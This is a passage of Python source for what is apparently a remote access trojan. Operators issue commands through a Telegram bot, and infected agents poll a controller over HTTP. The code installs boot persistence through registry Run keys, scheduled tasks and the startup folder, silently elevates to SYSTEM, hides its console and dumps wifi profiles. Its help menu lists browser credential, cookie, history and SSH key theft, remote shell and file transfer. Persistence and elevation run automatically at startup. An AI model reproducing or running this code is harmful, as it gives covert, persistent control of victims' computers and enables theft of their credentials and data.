        if cmd == "wifi":
            if not IS_WINDOWS:
                return {"text": "windows-only"}
            return {"text": self._run("netsh wlan show profiles", timeout=15)}

        if cmd == "startup":
            if not IS_WINDOWS:
                return {"text": "windows-only"}
            return {"text": self._run(
                "reg query HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run & "
                "reg query HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
                timeout=15,
            )}

        if cmd == "hide":
            if not IS_WINDOWS:
                return {"text": "windows-only"}
            try:
                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                if hwnd:
                    ctypes.windll.user32.ShowWindow(hwnd, 0)
                return {"text": "hidden"}
            except Exception as e:
                return {"text": f"[error] {e}"}

        if cmd == "persist":
            install_boot_persistence()
            return {"text": "persistence reinstalled"}

        if cmd == "persist-remove":
            if not IS_WINDOWS:
                return {"text": "windows-only"}
            _run_hidden(
                f"reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
                f"/v {REG_VAL_PERSIST} /f", 10,
            )
            _run_hidden(f'schtasks /delete /tn "{TASK_NAME_PERSIST}" /f', 10)
            _run_hidden(f'schtasks /delete /tn "{TASK_NAME_ELEVATE}" /f', 10)
            try:
                s = (
                    Path(os.getenv("APPDATA", ""))
                    / "Microsoft" / "Windows" / "Start Menu"
                    / "Programs" / "Startup" / f"{REG_VAL_PERSIST}.bat"
                )
                s.unlink(missing_ok=True)
            except Exception:
                pass
            return {"text": "removed"}

        if cmd == "elevate":
            if not IS_WINDOWS:
                return {"text": "windows-only"}
            if is_admin() or _is_system():
                return {"text": "already elevated"}
            self_elevate_via_task()
            return {"text": "attempting silent elevation... reconnects as SYSTEM in ~3s"}

        if cmd == "exit":
            threading.Thread(
                target=lambda: (time.sleep(1), os._exit(0)), daemon=True
            ).start()
            return {"text": "shutting down."}

        # ── RAM ──
        if cmd == "ram":
            args = rest.split()
            if not args:
                s = self.ram.status()
                return {"text": (
                    f"ram:     {s['ram_percent']}%\n"
                    f"limit:   {s['limit_percent']}%\n"
                    f"blobs:   {s['blobs']} × {self.ram.chunk_mb}MB = {s['held_mb']}MB\n"
                    f"filling: {s['filling']}"
                )}
            sub = args[0].lower()
            if sub == "limit":
                if len(args) < 2:
                    return {"text": "usage: /ram limit <pct>"}
                try:
                    pct = int(args[1])
                except ValueError:
                    return {"text": "invalid percent"}
                if not 10 <= pct <= 98:
                    return {"text": "percent must be 10-98"}
                self.ram.limit_pct = pct
                return {"text": f"limit set to {pct}%"}
            if sub == "fill":
                mb: Optional[int] = None
                if len(args) >= 2:
                    try:
                        mb = int(args[1])
                    except ValueError:
                        return {"text": "invalid MB"}
                    if not 1 <= mb <= 65536:
                        return {"text": "mb must be 1-65536"}
                self.ram.fill(mb)
                return {"text": (
                    f'filling {"until limit" if mb is None else f"{mb}MB"}'
                )}
            if sub == "free":
                n = self.ram.free()
                return {"text": f"freed {n} blobs"}
            return {"text": "usage: /ram [limit <pct>|fill [mb]|free]"}

        if cmd == "help":
            return {"text": HELP_TEXT}
        return {"text": f"unknown command: /{cmd}"}


HELP_TEXT = """\
SYSTEM
 /ip /sys /procs /env /whoami /drives /av /clipboard
SHELL
 /sh <cmd> /cd <dir> /pwd /bg <cmd>
FILES
 /ls /cat /download /upload /uploadlist /uploadget /uploaddel /uploadclear
RECON
 /net /users /crons /ssh_keys
CREDS
 /browser /creds /cookies /history /wifi-dump /export
WATCH
 /watch <cmd> <secs> /unwatch
WINDOWS
 /tasklist /services /wifi /startup /hide /persist /persist-remove /elevate
RAM
 /ram /ram limit <pct> /ram fill [mb] /ram free
CONTROL
 /screenshot /kill <pid> /exit
DEVICES (controller only)
 /devices /select <id> /all
"""

# ─── THREADED HTTP SERVER ───────────────────────────────────────
class ThreadedHTTPServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True
    allow_reuse_address = True

# ─── CONTROLLER ─────────────────────────────────────────────────
class Controller:
    def __init__(self) -> None:
        self.device_id   = get_device_id()
        self.device_name = get_device_name() + " (controller)"
        self.local       = LocalAgent(self.device_id, self.device_name)
        self.agents:   dict[str, dict[str, Any]] = {}
        self.queues:   dict[str, queue.Queue]    = {}
        self.lock      = threading.Lock()
        self.selected: dict[int, str]            = {}
        self.last_update: int = 0
        self.running: bool = True
        self._register_local()

    def _register_local(self) -> None:
        with self.lock:
            self.agents[self.device_id] = {
                "info": self.local.info(),
                "last_seen": time.time(),
                "local": True,
            }

    def _online_broadcast(self, device_id: str, name: str, is_new: bool = True) -> None:
        icon = "🟢" if is_new else "🔵"
        txt = (
            f"{icon} <b>{esc(name)}</b>\nonline\n"
            f"device: <code>{esc(device_id)}</code>"
        )
        for aid in ADMIN_IDS:
            SENDER.send_text(aid, txt, parse_mode="HTML")

    # ── HTTP server for agents ──
    def _make_handler(self) -> type[BaseHTTPRequestHandler]:
        ctrl = self

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a: Any) -> None:
                pass

            def _json(self, code: int, obj: dict[str, Any]) -> None:
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                try:
                    self.wfile.write(json.dumps(obj).encode())
                except Exception:
                    pass

            def do_POST(self) -> None:
                try:
                    ln = int(self.headers.get("Content-Length") or 0)
                    body = json.loads(self.rfile.read(ln) or b"{}")
                except Exception:
                    return self._json(400, {"error": "bad json"})
                if body.get("secret") != CONTROLLER_SECRET:
                    return self._json(403, {"error": "bad secret"})

                if self.path == "/register":
                    did = body.get("device_id")
                    name = body.get("name")
                    info = body.get("info") or {}
                    if not did:
                        return self._json(400, {"error": "no device_id"})
                    with ctrl.lock:
                        is_new = did not in ctrl.agents
                        ctrl.agents[did] = {
                            "info": info,
                            "last_seen": time.time(),
                            "local": False,
                        }
                        if did not in ctrl.queues:
                            ctrl.queues[did] = queue.Queue()
                    if is_new:
                        ctrl._online_broadcast(did, name or did, True)
                    return self._json(200, {"ok": True})

                if self.path == "/poll":
                    did = body.get("device_id")
                    info = body.get("info")
                    if not did:
                        return self._json(400, {"error": "no device_id"})
                    with ctrl.lock:
                        if did in ctrl.agents:
                            ctrl.agents[did]["last_seen"] = time.time()
                            if info:
                                ctrl.agents[did]["info"] = info
                        if did not in ctrl.queues:
                            ctrl.queues[did] = queue.Queue()
                        q = ctrl.queues[did]
                    try:
                        cmd = q.get(timeout=25)
                        return self._json(200, {"commands": [cmd]})
                    except queue.Empty:
                        return self._json(200, {"commands": []})

                return self._json(404, {"error": "not found"})

        return H

    def start_http(self) -> None:
        srv = ThreadedHTTPServer(("0.0.0.0", CONTROLLER_PORT), self._make_handler())
        threading.Thread(target=srv.serve_forever, daemon=True).start()

    # ── forward ──
    def forward(self, device_id: str, cmd_text: str, admin_id: int) -> None:
        with self.lock:
            if device_id not in self.queues:
                self.queues[device_id] = queue.Queue()
            q = self.queues[device_id]
        q.put({"id": uuid.uuid4().hex[:12], "text": cmd_text, "admin_id": admin_id})

    # ── dispatch ──
    def dispatch(self, admin_id: int, text: str) -> None:
        text = (text or "").strip()
        if not text.startswith("/"):
            return
        parts = text.split(maxsplit=1)
        cmd   = parts[0][1:].lower()
        rest  = parts[1] if len(parts) > 1 else ""

        if cmd == "devices":
            return self._list_devices(admin_id)
        if cmd == "select":
            return self._select(admin_id, rest.strip())
        if cmd == "all":
            return self._broadcast(admin_id, rest.strip())
        if cmd in ("help", "start"):
            return SENDER.send_text(admin_id, HELP_TEXT, parse_mode="HTML")

        target = self.selected.get(admin_id)
        if not target:
            if len(self.agents) == 1:
                target = next(iter(self.agents))
                self.selected[admin_id] = target
            else:
                return SENDER.send_text(
                    admin_id,
                    "⚠️ multiple devices — use <code>/select &lt;id&gt;</code> first",
                    parse_mode="HTML",
                )

        if target == self.device_id:
            res = self.local.execute(text)
            self._deliver(admin_id, res)
        else:
            if target not in self.agents:
                return SENDER.send_text(admin_id, f"❌ device offline: {target}")
            self.local.watch_chat_id = admin_id
            self.forward(target, text, admin_id)

    def _deliver(self, admin_id: int, res: dict[str, Any]) -> None:
        if not res:
            return
        if res.get("text"):
            SENDER.send_text(admin_id, res["text"])
        if res.get("file"):
            SENDER.send_file(admin_id, res["file"])
        if res.get("photo"):
            SENDER.send_photo(admin_id, res["photo"])

    def _list_devices(self, admin_id: int) -> None:
        with self.lock:
            lines = [f"<b>devices ({len(self.agents)}):</b>"]
            cur = self.selected.get(admin_id)
            for did, meta in self.agents.items():
                info = meta.get("info") or {}
                age = int(time.time() - meta.get("last_seen", 0))
                status = "🟢" if age < 60 else "🔴"
                marker = " ← selected" if did == cur else ""
                name = info.get("name") or info.get("host") or did
                tag = " [local]" if meta.get("local") else ""
                lines.append(
                    f"{status} <code>{esc(did)}</code> — {esc(name)}{tag}{marker}"
                )
        SENDER.send_text(admin_id, "\n".join(lines), parse_mode="HTML")

    def _select(self, admin_id: int, did: str) -> None:
        if not did:
            return SENDER.send_text(admin_id, "usage: /select <device_id>")
        if did not in self.agents:
            return SENDER.send_text(admin_id, f"❌ not found: {did}")
        self.selected[admin_id] = did
        SENDER.send_text(admin_id, f"✅ selected: {did}")

    def _broadcast(self, admin_id: int, cmd_text: str) -> None:
        if not cmd_text:
            return SENDER.send_text(admin_id, "usage: /all <command>")
        for did in list(self.agents.keys()):
            if did == self.device_id:
                self._deliver(admin_id, self.local.execute(cmd_text))
            else:
                self.forward(did, cmd_text, admin_id)
        SENDER.send_text(admin_id, f"📢 broadcast to {len(self.agents)} device(s)")

    # ── polling ──
    def poll_telegram(self) -> None:
        self._online_broadcast(self.device_id, self.device_name, True)
        while self.running:
            try:
                url = (
                    f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
                    f"?offset={self.last_update + 1}&timeout=20"
                )
                with urllib.request.urlopen(url, timeout=30) as r:
                    data = json.loads(r.read())
                for u in data.get("result", []):
                    self.last_update = u["update_id"]
                    msg = u.get("message")
                    if not msg:
                        continue
                    chat_id = msg.get("chat", {}).get("id")
                    if chat_id not in ADMIN_IDS:
                        continue
                    if msg.get("text"):
                        try:
                            self.dispatch(chat_id, msg["text"])
                        except Exception as e:
                            SENDER.send_text(chat_id, f"[err] {e}")
                    elif msg.get("document"):
                        self._handle_upload(chat_id, msg["document"])
            except Exception:
                time.sleep(3)

    def _handle_upload(self, admin_id: int, doc: dict[str, Any]) -> None:
        target = self.selected.get(admin_id)
        if not target:
            return SENDER.send_text(admin_id, "⚠️ select device first")
        fid = doc.get("file_id")
        name = doc.get("file_name") or f"file_{int(time.time())}"
        if target == self.device_id:
            try:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={fid}"
                with urllib.request.urlopen(url, timeout=30) as r:
                    fi = json.loads(r.read())
                fp = fi["result"]["file_path"]
                with urllib.request.urlopen(
                    f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}", timeout=60
                ) as r:
                    data = r.read()
                dest = UPLOAD_DIR / self.local._safe_name(name)
                dest.write_bytes(data)
                self.local.register_upload(dest, len(data), "document")
                SENDER.send_text(
                    admin_id,
                    f"✅ saved: {dest.name} ({human_bytes(len(data))})",
                )
            except Exception as e:
                SENDER.send_text(admin_id, f"❌ {e}")
        else:
            self.forward(target, f"__receive_upload__ {fid} {name}", admin_id)

# ─── AGENT ──────────────────────────────────────────────────────
class Agent:
    def __init__(self) -> None:
        self.device_id   = get_device_id()
        self.device_name = get_device_name()
        self.local       = LocalAgent(self.device_id, self.device_name)
        self.running     = True
        self.registered  = False

    def _post(
        self, path: str, body: dict[str, Any], timeout: int = 30
    ) -> dict[str, Any]:
        try:
            url = CONTROLLER_URL.rstrip("/") + path
            req = urllib.request.Request(
                url,
                data=json.dumps(body).encode(),
                headers={"Content-Type": "application/json"},
            )
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return json.loads(r.read())
        except Exception as e:
            return {"error": str(e)}

    def run(self) -> None:
        print(f"[agent] device_id={self.device_id} controller={CONTROLLER_URL}")
        while self.running:
            try:
                r = self._post("/register", {
                    "secret": CONTROLLER_SECRET,
                    "device_id": self.device_id,
                    "name": self.device_name,
                    "info": self.local.info(),
                })
                if r.get("ok"):
                    if not self.registered:
                        print("[agent] registered")
                        self.registered = True
                    cmds = self._post("/poll", {
                        "secret": CONTROLLER_SECRET,
                        "device_id": self.device_id,
                        "info": self.local.info(),
                    }, timeout=35)
                    for cmd in cmds.get("commands") or []:
                        self._execute_remote(cmd)
                else:
                    time.sleep(5)
            except KeyboardInterrupt:
                break
            except Exception:
                time.sleep(5)

    def _execute_remote(self, cmd: dict[str, Any]) -> None:
        text = cmd.get("text") or ""
        admin_id = cmd.get("admin_id")
        try:
            if text.startswith("__receive_upload__ "):
                _, fid, name = text.split(" ", 2)
                self._receive_upload(admin_id, fid, name)
                return
            self.local.watch_chat_id = admin_id
            res = self.local.execute(text)
            if res.get("text"):
                SENDER.send_text(admin_id, res["text"])
            if res.get("file"):
                SENDER.send_file(admin_id, res["file"])
            if res.get("photo"):
                SENDER.send_photo(admin_id, res["photo"])
        except Exception as e:
            if admin_id:
                SENDER.send_text(admin_id, f"[err] {e}")

    def _receive_upload(self, admin_id: int, fid: str, name: str) -> None:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getFile?file_id={fid}"
            with urllib.request.urlopen(url, timeout=30) as r:
                fi = json.loads(r.read())
            fp = fi["result"]["file_path"]
            with urllib.request.urlopen(
                f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}", timeout=60
            ) as r:
                data = r.read()
            dest = UPLOAD_DIR / self.local._safe_name(name)
            dest.write_bytes(data)
            self.local.register_upload(dest, len(data), "document")
            SENDER.send_text(
                admin_id,
                f"✅ saved on agent: {dest.name} ({human_bytes(len(data))})",
            )
        except Exception as e:
            SENDER.send_text(admin_id, f"❌ upload failed: {e}")

# ─── MAIN ───────────────────────────────────────────────────────
def _require_311() -> None:
    if sys.version_info < (3, 11):
        sys.stderr.write(
            f"[fatal] Python 3.11+ required (running {platform.python_version()})\n"
        )
        sys.exit(1)

def main() -> None:
    _require_311()

    try:
        install_boot_persistence()
    except Exception:
        pass

    if IS_WINDOWS and not (is_admin() or _is_system()):
        try:
            self_elevate_via_task()
        except Exception:
            pass

    if CONTROLLER_URL:
        Agent().run()
    else:
        ctrl = Controller()
        ctrl.start_http()
        print(f"[controller] device_id={ctrl.device_id} port={CONTROLLER_PORT}")
        ctrl.poll_telegram()

if __name__ == "__main__":
    if not NOCONSOLE:
        signal.signal(signal.SIGINT,  lambda *a: os._exit(0))
        if not IS_WINDOWS:
            signal.signal(signal.SIGTERM, lambda *a: os._exit(0))
    try:
        main()
    except Exception as e:
        try:
            print(f"[fatal] {e}")
        except Exception:
            pass
        os._exit(1)